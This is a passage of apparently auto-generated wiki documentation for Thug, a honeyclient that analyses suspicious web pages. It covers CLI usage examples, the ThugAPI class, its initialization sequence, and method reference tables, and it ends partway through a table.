    TA->>DPA: "iterate namespace (excluding url, local,\nlocal_nofetch, version, list_ua)"
    DPA->>API: "call matching ThugAPI setter"
    TA->>LI: "log_init(args.url)"
    TA->>DPA: "apply set_log_dir, set_log_quiet"
    DPA->>API: "ThugAPI.set_log_dir / set_log_quiet"
    TA->>PRE: "ThugPlugins(PRE_ANALYSIS_PLUGINS, self)"
    TA->>RUN: "p(args.url)"
    TA->>POST: "ThugPlugins(POST_ANALYSIS_PLUGINS, self)"
    TA->>LE: "log_event()"
```

Sources: [thug/thug.py:69-109]()

---

## Usage Examples

**Analyze a remote URL with IE 9.0 on Windows 7, verbose output:**

```
thug -u win7ie90 -v http://example.com/suspicious.html
```

**Analyze a local HTML file (no remote fetch):**

```
thug -x /path/to/page.html
```

**Route traffic through a SOCKS5 proxy:**

```
thug -p socks5://127.0.0.1:1080 http://example.com
```

**Use an HTTP proxy with credentials:**

```
thug -p http://user:pass@proxy.corp:8080 http://example.com
```

**Fire `click` and `storage` events and cap timer delays to 500 ms:**

```
thug -e click,storage -w 500 http://example.com
```

**Enable file and JSON logging to a specific directory:**

```
thug --file-logging --json-logging -n /var/log/thug/run1 http://example.com
```

**Override Flash version and disable Java:**

```
thug -S 9.0.124.0 -K http://example.com/exploit-kit.html
```

**Add a custom YARA URL classifier rule file:**

```
thug --urlclassifier /etc/thug/rules/my_urls.yar http://example.com
```

Sources: [thug/thug.py:112-530](), [docs/source/usage.rst:1-80]()

---

# Page: ThugAPI

# ThugAPI

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/workflows/codeql.yml](.github/workflows/codeql.yml)
- [.github/workflows/linux.yml](.github/workflows/linux.yml)
- [.github/workflows/osx.yml](.github/workflows/osx.yml)
- [docs/source/api.rst](docs/source/api.rst)
- [docs/source/build.rst](docs/source/build.rst)
- [pyproject.toml](pyproject.toml)
- [tests/ThugAPI/test_ThugAPI.py](tests/ThugAPI/test_ThugAPI.py)
- [tests/ThugAPI/test_abstractmethod.py](tests/ThugAPI/test_abstractmethod.py)
- [tests/functional/test_asyncprefetch.py](tests/functional/test_asyncprefetch.py)
- [tests/functional/test_classifiers.py](tests/functional/test_classifiers.py)
- [tests/functional/test_misc_chrome.py](tests/functional/test_misc_chrome.py)
- [tests/functional/test_misc_firefox.py](tests/functional/test_misc_firefox.py)
- [tests/functional/test_misc_ie100.py](tests/functional/test_misc_ie100.py)
- [tests/functional/test_misc_ie110.py](tests/functional/test_misc_ie110.py)
- [tests/functional/test_misc_ie60.py](tests/functional/test_misc_ie60.py)
- [tests/functional/test_misc_ie70.py](tests/functional/test_misc_ie70.py)
- [tests/functional/test_misc_ie90.py](tests/functional/test_misc_ie90.py)
- [tests/functional/test_misc_safari.py](tests/functional/test_misc_safari.py)
- [tests/functional/test_webtracking.py](tests/functional/test_webtracking.py)
- [tests/samples/misc/testHTMLAudioElement.html](tests/samples/misc/testHTMLAudioElement.html)
- [thug/Logging/modules/ExploitGraph.py](thug/Logging/modules/ExploitGraph.py)
- [thug/ThugAPI/IThugAPI.py](thug/ThugAPI/IThugAPI.py)
- [thug/ThugAPI/ThugAPI.py](thug/ThugAPI/ThugAPI.py)
- [thug/ThugAPI/ThugOpts.py](thug/ThugAPI/ThugOpts.py)
- [thug/ThugAPI/abstractmethod.py](thug/ThugAPI/abstractmethod.py)
- [thug/thug.py](thug/thug.py)
- [tools/distributed/requirements.txt](tools/distributed/requirements.txt)
- [utils/requirements.txt](utils/requirements.txt)

</details>



This page covers the programmatic Python interface for Thug: the `ThugAPI` class, the `IThugAPI` interface contract, and the `Thug` CLI subclass that implements the `analyze` method. It explains how to subclass `ThugAPI` to embed Thug in external tools, and documents the initialization sequence and method categories.

For a full reference of all configuration flags managed by `ThugOpts`, see [ThugOpts Configuration Options](#3.2). For a full method-by-method reference of the public API, see [ThugAPI Class Reference](#3.1). For command-line usage, see [Command-Line Usage](#2.3).

---

## Overview

`ThugAPI` is the central entry point for all Thug analyses. It owns the complete initialization sequence for every subsystem — JS engine, classifiers, logging, MIME handling, DOM objects — and exposes a flat method interface for configuring and triggering an analysis.

The class hierarchy is:

**Class hierarchy diagram**
```mermaid
classDiagram
    class IThugAPI {
        <<zope.interface.Interface>>
        +version()
        +get_useragent()
        +set_useragent(useragent)
        +run_local(url)
        +run_remote(url)
        +log_init(url)
        +analyze()
        +...()
    }

    class ThugAPI {
        +__init__(configuration_path)
        +run_local(url)
        +run_remote(url)
        +log_init(url)
        +log_event()
        +analyze() <<abstractmethod>>
    }

    class Thug {
        +args: argparse.Namespace
        +__init__(args)
        +analyze()
        +list_ua()
        +do_parse_arg(arg_name, arg_value)
    }

    IThugAPI <|.. ThugAPI : implementer
    ThugAPI <|-- Thug
```

Sources: [thug/ThugAPI/IThugAPI.py:1-30](), [thug/ThugAPI/ThugAPI.py:64-66](), [thug/thug.py:33-109]()

---

## Module Layout

The `thug/ThugAPI/` package contains:

| File | Purpose |
|------|---------|
| `ThugAPI.py` | Concrete base class with all configuration methods and the analysis runner |
| `IThugAPI.py` | Zope interface defining the required method signatures |
| `ThugOpts.py` | `ThugOpts` dict subclass holding all runtime flags |
| `ThugVulnModules.py` | Plugin version configuration (acropdf, shockwave, javaplugin, silverlight) |
| `Watchdog.py` | Timeout watchdog used inside `__run` |
| `OpaqueFilter.py` | Logging filter for quiet mode |
| `abstractmethod.py` | Custom `@abstractmethod` decorator |

Sources: [thug/ThugAPI/ThugAPI.py:19-58](), [thug/ThugAPI/IThugAPI.py:1-22](), [thug/ThugAPI/abstractmethod.py:1-14]()

---

## The IThugAPI Interface

`IThugAPI` is defined using `zope.interface.Interface`. `ThugAPI` declares conformance with the `@implementer(IThugAPI)` decorator.

```mermaid
graph LR
    subgraph "thug/ThugAPI/IThugAPI.py"
        IF["IThugAPI\n(zope.interface.Interface)"]
    end
    subgraph "thug/ThugAPI/ThugAPI.py"
        CLS["@implementer(IThugAPI)\nclass ThugAPI"]
    end
    IF -->|"contract"| CLS
```

Sources: [thug/ThugAPI/IThugAPI.py:22](), [thug/ThugAPI/ThugAPI.py:64-65]()

The interface lists every method that a valid implementation must expose, including all getters/setters for configuration flags, classifier and filter adders, `run_local`, `run_remote`, `log_init`, and `analyze`.

---

## The `abstractmethod` Decorator

The `analyze` method on `ThugAPI` is decorated with a custom `@abstractmethod` that raises `NotImplementedError` if called directly on the base class.

[thug/ThugAPI/abstractmethod.py:1-14]()

This is not Python's built-in `abc.abstractmethod`. It is a descriptor class that intercepts calls and raises `NotImplementedError` with the method name. Any subclass of `ThugAPI` must provide its own concrete `analyze` implementation.

```mermaid
sequenceDiagram
    participant "caller" as Caller
    participant "abstractmethod.__call__" as Decorator
    participant "ThugAPI.analyze" as Method

    Caller->>Decorator: analyze()
    Decorator->>Method: (wrapped)
    Method-->>Decorator: raises NotImplementedError
    Decorator-->>Caller: NotImplementedError("Method analyze is abstract")
```

Sources: [thug/ThugAPI/abstractmethod.py:1-14](), [thug/ThugAPI/ThugAPI.py:564-566]()

---

## Initialization Sequence

When `ThugAPI.__init__` is called, it runs a fixed sequence of private initializers:

```mermaid
flowchart TD
    A["ThugAPI.__init__(configuration_path)"]
    A --> B["__init_conf()\nsets log.configuration_path\nsets log.personalities_path"]
    B --> C["__init_jsengine()\nlog.JSEngine = JSEngine()"]
    C --> D["__init_pyhooks()\nlog.PyHooks = {}"]
    D --> E["__init_core()\nlog.ThugOpts = ThugOpts()\nlog.ThugVulnModules = ThugVulnModules()\nlog.MIMEHandler = MIMEHandler()\nlog.SchemeHandler = SchemeHandler()\nlog.Encoding = Encoding()\nlog.Magic = Magic()\nlog.WebTracking = WebTracking()\nlog.HTMLInspector = HTMLInspector()"]
    E --> F["__init_objcache()\nlog.Window = Window\nlog.DOMImplementation = DOMImplementation"]
    F --> G["__init_urlobjects()\nlog.UrlObjects = {}"]
    G --> H["__init_classifiers()\nlog.HTMLClassifier = HTMLClassifier()\nlog.JSClassifier = ...\nlog.VBSClassifier = ...\nlog.URLClassifier = ...\nlog.SampleClassifier = ...\nlog.TextClassifier = ...\nlog.CookieClassifier = ...\nlog.ImageClassifier = ..."]
    H --> I["__init_opaque_filter()\nself.opaque_filter = OpaqueFilter()"]
    I --> J["__init_trace()\nlog.Trace = None"]
```

Sources: [thug/ThugAPI/ThugAPI.py:66-131]()

All subsystem instances are attached to the `log` object (`logging.getLogger("Thug")`). This makes them accessible globally throughout the codebase without explicit dependency injection. This is a deliberate design pattern: `log.ThugOpts`, `log.MIMEHandler`, `log.JSEngine`, etc., act as a shared registry.

---

## The `log` Registry

The `log` object is used throughout Thug as a globally-accessible namespace for singleton subsystem instances. `ThugAPI.__init__` populates it:

| Attribute | Type | Set by |
|-----------|------|--------|
| `log.configuration_path` | `str` | `__init_conf` |
| `log.personalities_path` | `str` | `__init_conf` |
| `log.JSEngine` | `JSEngine` | `__init_jsengine` |
| `log.PyHooks` | `dict` | `__init_pyhooks` |
| `log.ThugOpts` | `ThugOpts` | `__init_core` |
| `log.ThugVulnModules` | `ThugVulnModules` | `__init_core` |
| `log.MIMEHandler` | `MIMEHandler` | `__init_core` |
| `log.SchemeHandler` | `SchemeHandler` | `__init_core` |
| `log.Encoding` | `Encoding` | `__init_core` |
| `log.Magic` | `Magic` | `__init_core` |
| `log.WebTracking` | `WebTracking` | `__init_core` |
| `log.HTMLInspector` | `HTMLInspector` | `__init_core` |
| `log.Window` | `Window` class ref | `__init_objcache` |
| `log.DOMImplementation` | `DOMImplementation` class ref | `__init_objcache` |
| `log.UrlObjects` | `dict` | `__init_urlobjects` |
| `log.HTMLClassifier` | `HTMLClassifier` | `__init_classifiers` |
| `log.JSClassifier` | `JSClassifier` | `__init_classifiers` |
| `log.VBSClassifier` | `VBSClassifier` | `__init_classifiers` |
| `log.URLClassifier` | `URLClassifier` | `__init_classifiers` |
| `log.SampleClassifier` | `SampleClassifier` | `__init_classifiers` |
| `log.TextClassifier` | `TextClassifier` | `__init_classifiers` |
| `log.CookieClassifier` | `CookieClassifier` | `__init_classifiers` |
| `log.ImageClassifier` | `ImageClassifier` | `__init_classifiers` |
| `log.ThugLogging` | `ThugLogging` | `log_init()` (deferred) |
| `log.HTTPSession` | `HTTPSession` | `run_local()` / `run_remote()` (deferred) |

Sources: [thug/ThugAPI/ThugAPI.py:77-131](), [thug/ThugAPI/ThugAPI.py:358-361](), [thug/ThugAPI/ThugAPI.py:473-562]()

---

## Analysis Entry Points

`ThugAPI` provides two analysis runner methods. Both reset classifier match state, initialize an `HTTPSession`, and delegate to a `DFT` traversal inside a `Watchdog` timeout guard.

### `run_local(url)`

Reads a local file from disk. If the file has a `.js` or `.jse` extension, wraps the content in an HTML scaffold before parsing. Calls `w3c.parseString(html)`, creates a `Window` at `about:blank`, then invokes `__run(window)`.

[thug/ThugAPI/ThugAPI.py:473-535]()

### `run_remote(url)`

Normalizes the URL scheme (prepends `http://` if missing), creates an empty `Window`, calls `window.open(url)` to trigger the initial HTTP fetch, then invokes `__run(window)` if a window is returned.

[thug/ThugAPI/ThugAPI.py:537-562]()

### `__run(window)`

Acquires the JS engine lock (`log.JSEngine.JSLocker`), starts the `Watchdog` timer, constructs a `DFT` from the window, and calls `dft.run()`.

[thug/ThugAPI/ThugAPI.py:464-471]()

```mermaid
flowchart TD
    A["run_local(url) or run_remote(url)"]
    A --> B["__reset_classifiers_matches()"]
    B --> C["log.HTTPSession = HTTPSession()"]
    C --> D["w3c.parseString(html)\nWindow(...)"]
    D --> E["__run(window)"]
    E --> F["JSEngine.JSLocker\n(context lock)"]
    F --> G["Watchdog(ThugOpts.timeout)"]
    G --> H["DFT(window).run()"]
```

Sources: [thug/ThugAPI/ThugAPI.py:460-562]()

---

## `log_init` and `log_event`

Before calling a run method, `log_init(url)` must be called. It instantiates `ThugLogging` and sets the base output directory:

```python
def log_init(self, url):
    log.ThugLogging = ThugLogging()
    log.ThugLogging.set_basedir(url)
```

After analysis completes, `log_event()` flushes accumulated log data:

```python
def log_event(self):
    log.ThugLogging.log_event()
```

[thug/ThugAPI/ThugAPI.py:358-361](), [thug/ThugAPI/ThugAPI.py:454-455]()

---

## Method Categories

`ThugAPI` methods fall into these categories:

**Browser personality and behavior**

| Method | Effect |
|--------|--------|
| `set_useragent(ua)` / `get_useragent()` | Sets `log.ThugOpts.useragent` |
| `set_events(events)` / `get_events()` | Sets `log.ThugOpts.events` (comma-separated string) |
| `set_delay(ms)` / `get_delay()` | Max setTimeout/setInterval delay |
| `set_referer(r)` / `get_referer()` | HTTP Referer header value |
| `set_proxy(p)` / `get_proxy()` | Proxy URL (http/socks4/socks5/socks5h) |
| `set_no_fetch()` | Prevents fetching of remote resources |
| `set_broken_url()` / `get_broken_url()` | Enables broken URL mode |
| `set_ssl_verify()` / `get_ssl_verify()` | Enables SSL certificate verification |
| `set_timeout(s)` / `set_connect_timeout(s)` | Analysis and connection timeouts |

**Logging output**

| Method | Effect |
|--------|--------|
| `set_file_logging()` | Enables flat file logging |
| `set_json_logging()` | Enables JSON report output |
| `set_elasticsearch_logging()` | Enables Elasticsearch output |
| `set_features_logging()` | Enables feature vector logging |
| `enable_code_logging()` / `disable_code_logging()` | JS/VBS code snippet logging |
| `enable_cert_logging()` / `disable_cert_logging()` | TLS certificate logging |
| `set_log_dir(logdir)` | Sets absolute log output directory |
| `set_log_output(output)` | Adds a file handler to the logger |
| `set_log_quiet()` | Suppresses console output |

**Plugin version configuration**

| Method | Effect |
|--------|--------|
| `set_acropdf_pdf(version)` | Adobe Reader version for emulation |
| `disable_acropdf()` | Removes Adobe Reader plugin |
| `set_shockwave_flash(version)` | Flash version for emulation |
| `disable_shockwave_flash()` | Removes Flash plugin |
| `set_javaplugin(version)` | Java plugin version |
| `disable_javaplugin()` | Removes Java plugin |
| `set_silverlight(version)` | Silverlight version |
| `disable_silverlight()` | Removes Silverlight |

**Classifier and filter management**

| Method pattern | Effect |
|----------------|--------|
| `add_htmlclassifier(rule)` | Adds a YARA rule file to `log.HTMLClassifier` |
| `add_urlclassifier(rule)` | Adds a YARA rule file to `log.URLClassifier` |
| `add_jsclassifier(rule)` | Adds a YARA rule file to `log.JSClassifier` |
| `add_vbsclassifier(rule)` | Adds a YARA rule file to `log.VBSClassifier` |
| `add_sampleclassifier(rule)` | Adds a YARA rule file to `log.SampleClassifier` |
| `add_cookieclassifier(rule)` | Adds a YARA rule file to `log.CookieClassifier` |
| `add_textclassifier(rule)` | Adds a YARA rule file to `log.TextClassifier` |
| `add_imageclassifier(rule)` | Adds a YARA rule file to `log.ImageClassifier` |
| `add_htmlfilter(f)` / `add_urlfilter(f)` / ... | Adds filter rule files |
| `add_customclassifier(cls_type, method)` | Registers a Python callback for a classifier type |
| `reset_customclassifiers()` | Clears all custom classifier callbacks |

**PyHooks registration**

| Method | Effect |
|--------|--------|
| `register_pyhook(module, method, hook)` | Registers a Python hook in `log.PyHooks[module][method]` |

Sources: [thug/ThugAPI/ThugAPI.py:145-453]()

---

## The `Thug` CLI Subclass

`thug/thug.py` defines the `Thug` class as a concrete subclass of `ThugAPI`. It provides the `analyze()` implementation consumed by the `thug` entry point (defined in `pyproject.toml` as `thug = "thug.thug:main"`).

```mermaid
flowchart TD
    A["main() in thug/thug.py"]
    A --> B["parse_args() -> argparse.Namespace"]
    B --> C["Thug(args).__call__()\ncalls self.analyze()"]
    C --> D["version() if --version"]
    D --> E["list_ua() if --list-ua"]
    E --> F["do_parse_arg() for each CLI flag\ncalls matching set_/enable_/disable_ method"]
    F --> G["log_init(args.url)"]
    G --> H["set_log_dir / set_log_quiet"]
    H --> I["ThugPlugins(PRE_ANALYSIS_PLUGINS)()"]
    I --> J["run_local(url) or run_remote(url)"]
    J --> K["ThugPlugins(POST_ANALYSIS_PLUGINS)()"]
    K --> L["log_event()"]
```

Sources: [thug/thug.py:33-109]()

`do_parse_arg` maps argument names directly to `ThugAPI` method names. For example, the parsed argument `set_useragent` maps to `self.set_useragent(value)`. This eliminates the need for a separate dispatch table.

[thug/thug.py:50-68]()

---

## Subclassing ThugAPI

To embed Thug programmatically, subclass `ThugAPI` and implement `analyze()`. The standard usage pattern from the test suite is:

```python
from thug.ThugAPI.ThugAPI import ThugAPI

class MyAnalyzer(ThugAPI):
    def __init__(self):
        ThugAPI.__init__(self)

    def analyze(self):
        self.set_useragent("win7ie90")
        self.set_events("click,storage")
        self.set_connect_timeout(2)
        self.disable_cert_logging()
        self.set_json_logging()
        self.log_init(url)
        self.run_remote(url)
        self.log_event()
```

The mandatory sequence for any analysis is:
1. Call configuration setters
2. Call `log_init(url)` — creates `ThugLogging` and sets the output directory
3. Call `run_local(url)` or `run_remote(url)`
4. Call `log_event()` — flushes all collected log data

Sources: [docs/source/api.rst:17-53](), [tests/functional/test_misc_ie90.py:18-31](), [tests/functional/test_misc_ie60.py:13-33]()

---

## Subclass Relationship Diagram (Code Entities)

```mermaid
graph TD
    subgraph "thug/ThugAPI/"
        IThugAPI["IThugAPI\n(zope.interface.Interface)"]
        ThugAPI["ThugAPI\n@implementer(IThugAPI)"]
        ThugOpts["ThugOpts\n(dict subclass)"]
        ThugVulnModules["ThugVulnModules"]
        Watchdog["Watchdog"]
        OpaqueFilter["OpaqueFilter"]
        abstractmethod["abstractmethod\n(descriptor)"]
    end

    subgraph "thug/thug.py"
        Thug["Thug\n(ThugAPI subclass)"]
        parse_args["parse_args()"]
        main["main()"]
    end

    subgraph "User Code"
        Custom["Custom subclass\nimplements analyze()"]
    end

    IThugAPI -->|"implemented by"| ThugAPI
    ThugAPI -->|"inherits"| Thug
    ThugAPI -->|"inherits"| Custom
    ThugAPI -->|"creates log.ThugOpts"| ThugOpts
    ThugAPI -->|"creates log.ThugVulnModules"| ThugVulnModules
    ThugAPI -->|"uses"| Watchdog
    ThugAPI -->|"uses"| OpaqueFilter
    ThugAPI -->|"decorates analyze()"| abstractmethod
    main -->|"instantiates"| Thug
    parse_args -->|"returns args to"| Thug
```

Sources: [thug/ThugAPI/ThugAPI.py:1-566](), [thug/thug.py:33-109](), [pyproject.toml:107-108]()

---

# Page: ThugAPI Class Reference

# ThugAPI Class Reference

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/workflows/codeql.yml](.github/workflows/codeql.yml)
- [.github/workflows/linux.yml](.github/workflows/linux.yml)
- [.github/workflows/osx.yml](.github/workflows/osx.yml)
- [docs/source/api.rst](docs/source/api.rst)
- [docs/source/build.rst](docs/source/build.rst)
- [pyproject.toml](pyproject.toml)
- [tests/ThugAPI/test_ThugAPI.py](tests/ThugAPI/test_ThugAPI.py)
- [tests/ThugAPI/test_abstractmethod.py](tests/ThugAPI/test_abstractmethod.py)
- [tests/functional/test_asyncprefetch.py](tests/functional/test_asyncprefetch.py)
- [tests/functional/test_classifiers.py](tests/functional/test_classifiers.py)
- [tests/functional/test_misc_chrome.py](tests/functional/test_misc_chrome.py)
- [tests/functional/test_misc_firefox.py](tests/functional/test_misc_firefox.py)
- [tests/functional/test_misc_ie100.py](tests/functional/test_misc_ie100.py)
- [tests/functional/test_misc_ie110.py](tests/functional/test_misc_ie110.py)
- [tests/functional/test_misc_ie60.py](tests/functional/test_misc_ie60.py)
- [tests/functional/test_misc_ie70.py](tests/functional/test_misc_ie70.py)
- [tests/functional/test_misc_ie90.py](tests/functional/test_misc_ie90.py)
- [tests/functional/test_misc_safari.py](tests/functional/test_misc_safari.py)
- [tests/functional/test_webtracking.py](tests/functional/test_webtracking.py)
- [tests/samples/misc/testHTMLAudioElement.html](tests/samples/misc/testHTMLAudioElement.html)
- [thug/Logging/modules/ExploitGraph.py](thug/Logging/modules/ExploitGraph.py)
- [thug/ThugAPI/IThugAPI.py](thug/ThugAPI/IThugAPI.py)
- [thug/ThugAPI/ThugAPI.py](thug/ThugAPI/ThugAPI.py)
- [thug/ThugAPI/ThugOpts.py](thug/ThugAPI/ThugOpts.py)
- [thug/ThugAPI/abstractmethod.py](thug/ThugAPI/abstractmethod.py)
- [thug/thug.py](thug/thug.py)
- [tools/distributed/requirements.txt](tools/distributed/requirements.txt)
- [utils/requirements.txt](utils/requirements.txt)

</details>



This page documents all public methods of the `ThugAPI` class defined in [thug/ThugAPI/ThugAPI.py](). It serves as the primary reference for programmatic use of Thug. For context on how `ThugAPI` relates to the `IThugAPI` interface contract and the `Thug` CLI subclass, see the parent page [ThugAPI](#3). For details on the configuration flags that the setters manipulate, see [ThugOpts Configuration Options](#3.2).

---

## Class Overview

`ThugAPI` is decorated with `@implementer(IThugAPI)` (Zope interface) and declares one abstract method, `analyze`, which every concrete subclass must override.

**Class diagram: ThugAPI, IThugAPI, and Thug**

```mermaid
classDiagram
    class IThugAPI {
        <<Interface>>
        +version()
        +get_useragent()
        +set_useragent(useragent)
        +run_local(url)
        +run_remote(url)
        +analyze()
    }

    class ThugAPI {
        +__init__(configuration_path)
        +version()
        +run_local(url)
        +run_remote(url)
        +analyze() <<abstractmethod>>
    }

    class Thug {
        +args : argparse.Namespace
        +__init__(args)
        +analyze()
        +list_ua()
        +do_parse_arg(arg_name, arg_value)
    }

    IThugAPI <|.. ThugAPI : implements
    ThugAPI <|-- Thug : subclasses
```

Sources: [thug/ThugAPI/ThugAPI.py:64-66](), [thug/ThugAPI/IThugAPI.py:22](), [thug/thug.py:33-109]()

---

## Constructor and Initialization

```
ThugAPI.__init__(configuration_path=thug.__configuration_path__)
```

The constructor runs six private init steps in order. Each step sets attributes on the module-level `log` object (which is the `logging.getLogger("Thug")` logger used as a global state carrier throughout the codebase).

**Diagram: `__init__` initialization chain**

```mermaid
flowchart TD
    A["ThugAPI.__init__()"]
    A --> B["__init_conf()\nlog.configuration_path\nlog.personalities_path"]
    A --> C["__init_jsengine()\nlog.JSEngine = JSEngine()"]
    A --> D["__init_pyhooks()\nlog.PyHooks = {}"]
    A --> E["__init_core()\nlog.ThugOpts = ThugOpts()\nlog.ThugVulnModules\nlog.MIMEHandler\nlog.SchemeHandler\nlog.Encoding\nlog.Magic\nlog.WebTracking\nlog.HTMLInspector"]
    A --> F["__init_objcache()\nlog.Window = Window\nlog.DOMImplementation"]
    A --> G["__init_urlobjects()\nlog.UrlObjects = {}"]
    A --> H["__init_classifiers()\nlog.HTMLClassifier\nlog.JSClassifier\nlog.VBSClassifier\nlog.URLClassifier\nlog.SampleClassifier\nlog.TextClassifier\nlog.CookieClassifier\nlog.ImageClassifier"]
    A --> I["__init_opaque_filter()\nself.opaque_filter = OpaqueFilter()"]
    A --> J["__init_trace()\nlog.Trace = None"]
```

Sources: [thug/ThugAPI/ThugAPI.py:66-131]()

---

## Abstract Method Pattern

`ThugAPI` uses a custom `abstractmethod` decorator defined in [thug/ThugAPI/abstractmethod.py](). Unlike `abc.abstractmethod`, this raises `NotImplementedError` at call time rather than at instantiation time, allowing `ThugAPI` itself to be instantiated (as the test suite does directly). Any call to `analyze()` on a bare `ThugAPI` instance raises `NotImplementedError`.

The `Thug` subclass in [thug/thug.py:69-109]() provides the concrete `analyze()` implementation, which:
1. Calls configuration setters based on parsed CLI args.
2. Calls `log_init(url)`.
3. Runs `ThugPlugins(PRE_ANALYSIS_PLUGINS)`.
4. Calls either `run_local` or `run_remote`.
5. Runs `ThugPlugins(POST_ANALYSIS_PLUGINS)`.
6. Calls `log_event()`.

Sources: [thug/ThugAPI/abstractmethod.py](), [thug/thug.py:69-109]()

---

## Method Reference

Methods are grouped by functional category.

### Version

| Method | Signature | Description |
|---|---|---|
| `version` | `version() → None` | Prints Thug version and JS engine version to stdout, then calls `sys.exit(0)`. |

Sources: [thug/ThugAPI/ThugAPI.py:136-143]()

---

### Browser Personality

These methods get and set the emulated browser identity. The value is stored in `log.ThugOpts.useragent` and is used by the `Window` constructor and the `Navigator` class.

| Method | Signature | Description |
|---|---|---|
| `get_useragent` | `() → str` | Returns the current user agent key (e.g. `"winxpie60"`). |
| `set_useragent` | `(useragent: str) → None` | Sets the browser personality. Must be a key from the personality registry. Default: `"winxpie60"`. |
| `get_referer` | `() → str` | Returns the current HTTP `Referer` header value. |
| `set_referer` | `(referer: str) → None` | Sets the `Referer` header. Default: `"about:blank"`. |
| `get_events` | `() → list` | Returns the list of extra DOM events to dispatch. `load` and `mousemove` are always dispatched and are not in this list. |
| `set_events` | `(events: str) → None` | Sets DOM events from a comma-separated string, e.g. `"click,storage"`. Duplicates are removed. |
| `get_delay` | `() → int` | Returns the maximum `setTimeout`/`setInterval` delay cap in milliseconds. |
| `set_delay` | `(delay: int) → None` | Caps `setTimeout`/`setInterval` delays to `delay` ms. Default: `0` (no cap). |

Sources: [thug/ThugAPI/ThugAPI.py:145-160](), [thug/ThugAPI/ThugOpts.py:52-55]()

---

### Network Configuration

| Method | Signature | Description |
|---|---|---|
| `get_proxy` | `() → str\|None` | Returns the current proxy URL, or `None` if unset. |
| `set_proxy` | `(proxy: str) → None` | Sets proxy. Accepted schemes: `http`, `socks4`, `socks5`, `socks5h`. Invalid schemes cause an exit. |
| `get_raise_for_proxy` | `() → bool` | Returns whether proxy errors raise exceptions. Default: `True`. |
| `set_raise_for_proxy` | `(raise_for_proxy: bool) → None` | Controls whether proxy connection failures raise. The `Thug` CLI sets this to `False` before arg processing. |
| `get_timeout` | `() → int` | Returns the analysis session timeout in seconds. |
| `set_timeout` | `(timeout: int) → None` | Sets the analysis session timeout. Default: `600`. |
| `get_connect_timeout` | `() → int` | Returns the HTTP connection timeout in seconds. |
| `set_connect_timeout` | `(timeout: int) → None` | Sets the HTTP connection timeout. Default: `10`. |
| `get_proxy_connect_timeout` | `() → int` | Returns the proxy connection timeout in seconds. |
| `set_proxy_connect_timeout` | `(timeout: int) → None` | Sets the proxy connection timeout. Default: `5`. |
| `get_ssl_verify` | `() → bool` | Returns whether SSL certificates are verified. |
| `set_ssl_verify` | `() → None` | Enables SSL certificate verification. Default: disabled. |
| `get_mongodb_address` | `() → str\|None` | Returns the configured MongoDB address override. |
| `set_mongodb_address` | `(mongodb_address: str) → None` | Overrides the MongoDB address from `thug.conf`. |

Sources: [thug/ThugAPI/ThugAPI.py:212-385]()

---

### Analysis Mode Flags

| Method | Signature | Description |
|---|---|---|
| `get_attachment` | `() → bool` | Returns whether attachment mode is enabled. |
| `set_attachment` | `() → None` | Enables attachment mode (treats all fetched content as file attachments). |
| `get_extensive` | `() → bool` | Returns whether extensive link-following mode is enabled. |
| `set_extensive` | `() → None` | Enables extensive mode (follows all linked pages). |
| `reset_extensive` | `() → None` | Disables extensive mode. |
| `get_broken_url` | `() → bool` | Returns whether broken URL mode is enabled. |
| `set_broken_url` | `() → None` | Enables broken URL mode (suppresses URL normalization errors). |
| `get_async_prefetch` | `() → bool` | Returns whether async prefetch mode is active. |
| `set_async_prefetch` | `() → None` | Enables async prefetch (uses `requests-futures` for concurrent fetches). |
| `reset_async_prefetch` | `() → None` | Disables async prefetch. |
| `set_no_fetch` | `() → None` | Disables all remote fetching (analysis only processes the initial document). |
| `enable_download_prevent` | `() → None` | Enables the download prevention mechanism (default: enabled). |
| `disable_download_prevent` | `() → None` | Disables download prevention. |
| `get_threshold` | `() → int` | Returns the maximum page fetch count. `0` means unlimited. |
| `set_threshold` | `(threshold: int) → None` | Limits the number of pages fetched during an analysis session. |
| `get_web_tracking` | `() → bool` | Returns whether web tracking inspection is enabled. |
| `set_web_tracking` | `() → None` | Enables `WebTracking` cookie and storage monitoring. |

Sources: [thug/ThugAPI/ThugAPI.py:163-330]()

---

### Debug and Verbosity

| Method | Signature | Description |
|---|---|---|
| `set_verbose` | `() → None` | Sets log level to `INFO` and sets `log.ThugOpts.verbose = True`. |
| `set_debug` | `() → None` | Sets log level to `DEBUG` and sets `log.ThugOpts.debug = True`. |
| `set_ast_debug` | `() → None` | Enables AST debug output during JS parsing. |
| `set_http_debug` | `() → None` | Increments `log.ThugOpts.http_debug` by 1. Can be called multiple times. |

Sources: [thug/ThugAPI/ThugAPI.py:233-245]()

---

### Logging Backends

Each logging backend is gated by a flag on `ThugOpts`. Setting multiple backends simultaneously is supported.

| Method | Signature | Description |
|---|---|---|
| `get_file_logging` | `() → bool` | Returns whether flat-file logging is enabled. |
| `set_file_logging` | `() → None` | Enables flat-file logging to the base log directory. |
| `get_json_logging` | `() → bool` | Returns whether JSON report logging is enabled. |
| `set_json_logging` | `() → None` | Enables JSON report generation. Requires `set_file_logging()` to also be called. |
| `get_elasticsearch_logging` | `() → bool` | Returns whether Elasticsearch logging is enabled. |
| `set_elasticsearch_logging` | `() → None` | Enables Elasticsearch logging and suppresses the `elasticsearch` library log to `ERROR`. |
| `get_features_logging` | `() → bool` | Returns whether HTML feature statistics logging is enabled. |
| `set_features_logging` | `() → None` | Enables per-page feature extraction logging. |
| `reset_features_logging` | `() → None` | Disables feature extraction logging. |
| `enable_code_logging` | `() → None` | Enables logging of intercepted JS/VBS code snippets (default: enabled). |
| `disable_code_logging` | `() → None` | Disables code snippet logging. |
| `enable_cert_logging` | `() → None` | Enables logging of TLS certificate details (default: enabled). |
| `disable_cert_logging` | `() → None` | Disables certificate logging. |
| `get_image_processing` | `() → bool` | Returns whether image OCR processing is enabled. |
| `set_image_processing` | `() → None` | Enables image processing (OCR via `pytesseract`). |
| `reset_image_processing` | `() → None` | Disables image processing. |
| `enable_screenshot` | `() → None` | Enables HTML-to-PDF screenshot capture via `weasyprint`. |
| `disable_screenshot` | `() → None` | Disables screenshot capture. |
| `enable_awis` | `() → None` | Enables Alexa Web Information Service domain queries. |
| `disable_awis` | `() → None` | Disables AWIS queries. |
| `disable_honeyagent` | `() → None` | Disables HoneyAgent Java sandbox integration. |

Sources: [thug/ThugAPI/ThugAPI.py:178-356]()

---

### Log Output Routing

| Method | Signature | Description |
|---|---|---|
